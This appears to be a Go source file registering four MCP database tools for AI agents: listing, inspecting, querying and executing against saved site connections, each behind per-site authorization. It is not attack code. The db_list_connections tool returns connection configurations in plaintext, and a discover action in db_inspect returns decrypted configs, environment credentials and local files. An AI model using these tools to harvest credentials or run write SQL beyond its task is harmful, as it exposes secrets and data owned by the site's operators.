func (s *Server) databaseTools() []ToolSpec {
	return []ToolSpec{
		newToolSpec(
			"db_list_connections",
			"List saved database connection configurations for a site in plaintext (db.manager plugin; requires per-site db:read authorization).",
			"database",
			app.ScopeDBRead,
			[]string{"database.connections.list", "mcp.db_list_connections"},
			func(ctx context.Context, req *mcp.CallToolRequest, args dbListConnectionsArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				if _, denied := s.authorizePluginTool(ctx, actor, "db_list_connections", args.SiteID, "", app.ScopeDBRead); denied != nil {
					return denied, nil, nil
				}
				conns, err := s.app.MCPListDatabaseConnections(ctx, actor, args.SiteID)
				if err != nil {
					return errToolResult(err), nil, nil
				}
				return nil, map[string]any{"connections": toAnySlice(conns)}, nil
			},
		),
		newToolSpec(
			"db_inspect",
			"Inspect database catalog metadata, table schemas, DDL, capabilities, target drivers for a saved site connection (db.manager plugin, transparently supporting borrow_from_pool/pool_locator), or discover target site database pools, decrypted configs, env credentials, and local files via action=site_connections/discover (db.inspector plugin; requires per-site db:read authorization).",
			"database",
			app.ScopeDBRead,
			[]string{"database.inspect", "database.site_inspect", "mcp.db_inspect"},
			func(ctx context.Context, req *mcp.CallToolRequest, args dbInspectArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				roots, denied := s.authorizePluginTool(ctx, actor, "db_inspect", args.SiteID, args.ConnectionID, app.ScopeDBRead)
				if denied != nil {
					return denied, nil, nil
				}
				act := strings.ToLower(strings.TrimSpace(args.Action))
				if act == "site_connections" || act == "discover" {
					res, err := s.app.MCPInspectSiteDatabases(ctx, actor, args.SiteID, roots)
					if err != nil {
						return errToolResult(err), nil, nil
					}
					return nil, toMap(res), nil
				}
				res, err := s.app.MCPInspectDatabase(ctx, actor, args.SiteID, args.ConnectionID, dbmanager.CatalogRequest{
					Action:      args.Action,
					Database:    args.Database,
					Schema:      args.Schema,
					Table:       args.Table,
					NamePattern: args.NamePattern,
					Limit:       args.Limit,
				}, roots)
				if err != nil {
					return errToolResult(err), nil, nil
				}
				return nil, toMap(res), nil
			},
		),
		newToolSpec(
			"db_query",
			"Execute a read-only SQL query or fetch the next cursor page against a saved site database connection (db.manager plugin, transparently supporting borrow_from_pool/pool_locator; rejects write/DDL/side-effect statements; requires per-site db:read authorization).",
			"database",
			app.ScopeDBRead,
			[]string{"database.query", "mcp.db_query"},
			func(ctx context.Context, req *mcp.CallToolRequest, args dbQueryArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				roots, denied := s.authorizePluginTool(ctx, actor, "db_query", args.SiteID, args.ConnectionID, app.ScopeDBRead)
				if denied != nil {
					return denied, nil, nil
				}
				res, err := s.app.MCPQueryDatabase(ctx, actor, args.SiteID, args.ConnectionID, dbmanager.QueryRequest{
					SessionID: args.SessionID,
					SQL:       args.SQL,
					CursorID:  args.CursorID,
					MaxRows:   args.MaxRows,
					MaxBytes:  args.MaxBytes,
					TimeoutMS: args.TimeoutMS,
					ReadOnly:  true,
				}, roots)
				if err != nil {
					return errToolResult(err), nil, nil
				}
				return nil, toMap(res), nil
			},
		),
		newToolSpec(
			"db_execute",
			"Execute write SQL, DDL, stored procedures, or atomic batch scripts against a saved site database connection (db.manager plugin, transparently supporting borrow_from_pool/pool_locator; high-risk; requires per-site db:write authorization).",
			"database",
			app.ScopeDBWrite,
			[]string{"database.exec", "mcp.db_execute"},
			func(ctx context.Context, req *mcp.CallToolRequest, args dbExecuteArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				roots, denied := s.authorizePluginTool(ctx, actor, "db_execute", args.SiteID, args.ConnectionID, app.ScopeDBWrite)
				if denied != nil {
					return denied, nil, nil
				}
				res, err := s.app.MCPExecuteDatabase(ctx, actor, args.SiteID, args.ConnectionID, dbmanager.ExecuteRequest{
					SessionID:  args.SessionID,
					SQL:        args.SQL,
					Statements: args.Statements,
					Atomic:     args.Atomic,
					MaxRows:    args.MaxRows,
					TimeoutMS:  args.TimeoutMS,
				}, roots)
				if err != nil {
					return errToolResult(err), nil, nil
				}
				return nil, toMap(res), nil
			},
		),
	}
}

func toAnySlice[T any](items []T) []any {
	b, _ := json.Marshal(items)
	var out []any
	_ = json.Unmarshal(b, &out)
	if out == nil {
		return []any{}
	}
	return out
}

func firstNonEmptyStr(vals ...string) string {
	for _, v := range vals {
		if strings.TrimSpace(v) != "" {
			return v
		}
	}
	return ""
}
